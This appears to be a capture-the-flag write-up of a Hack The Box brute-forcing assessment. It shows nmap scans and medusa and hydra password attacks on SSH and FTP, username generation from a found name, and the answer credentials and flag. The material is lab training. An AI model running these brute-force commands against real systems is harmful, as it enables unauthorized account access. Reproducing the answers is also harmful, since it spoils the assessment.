Skills Assessment Part 2

This is the second part of the skills assessment. YOU NEED TO COMPLETE THE FIRST PART BEFORE STARTING THIS. Use the username you were given when you completed part 1 of the skills assessment to brute force the login on the target instance.

Question 1
What is the username of the ftp user you find via brute-forcing?
> sudo nmap 154.57.164.69 -p 39830 -sV
PORT      STATE SERVICE VERSION
39830/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)

> medusa -h 154.57.164.69 -n 39830 -u satwossh -P /home/checkmate/Downloads/SecLists/Passwords/Common-Credentials/2023-200_most_used_passwords.txt -M ssh -t 3
026-10-30 02:45:24 ACCOUNT FOUND: [ssh] Host: 154.57.164.69 User: satwossh Password: password1 [SUCCESS]

> ssh satwossh@154.57.164.69 -p 39830
satwossh@ng-1828724-loginbfsatwo-truha-56896795cf-r5dj5:~$ cat IncidentReport.txt
I found: Thomas Smith

Security Operations Teamsatwossh@ng-1828724-loginbfsatwo-truha-56896795cf-r5dj5:~$ cd username-anarchy/
satwossh@ng-1828724-loginbfsatwo-truha-56896795cf-r5dj5:~/username-anarchy$ ./username-anarchy Thomas Smith > thomas.txt


satwossh@ng-1828724-loginbfsatwo-truha-56896795cf-r5dj5:~$ netstat -tulpn | grep LISTEN
(No info could be read for "-p": geteuid()=1000 but you should be root.)
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -                   
tcp6       0      0 :::22                   :::*                    LISTEN      -                   
tcp6       0      0 :::21                   :::*                    LISTEN      -                   
satwossh@ng-1828724-loginbfsatwo-truha-56896795cf-r5dj5:~$ nmap localhost
Starting Nmap 7.80 ( https://nmap.org ) at 2026-10-30 01:49 UTC
Nmap scan report for localhost (127.0.0.1)
Host is up (0.00020s latency).
Other addresses for localhost (not scanned): ::1
Not shown: 998 closed ports
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh

satwossh@ng-1828724-loginbfsatwo-truha-56896795cf-r5dj5:~$ hydra -L ~/username-anarchy/thomas.txt -P passwords.txt -f ftp://127.0.0.1 
[21][ftp] host: 127.0.0.1   login: thomas   password: 

satwossh@ng-1828724-loginbfsatwo-rda0u-f8f6b8f79-fmxfh:~/username-anarchy$ ftp 127.0.0.1 21
ftp> get flag.txt
satwossh@ng-1828724-loginbfsatwo-rda0u-f8f6b8f79-fmxfh:~/username-anarchy$ cat flag.txt 
HTB{brut3f0rc1ng_succ3ssful}
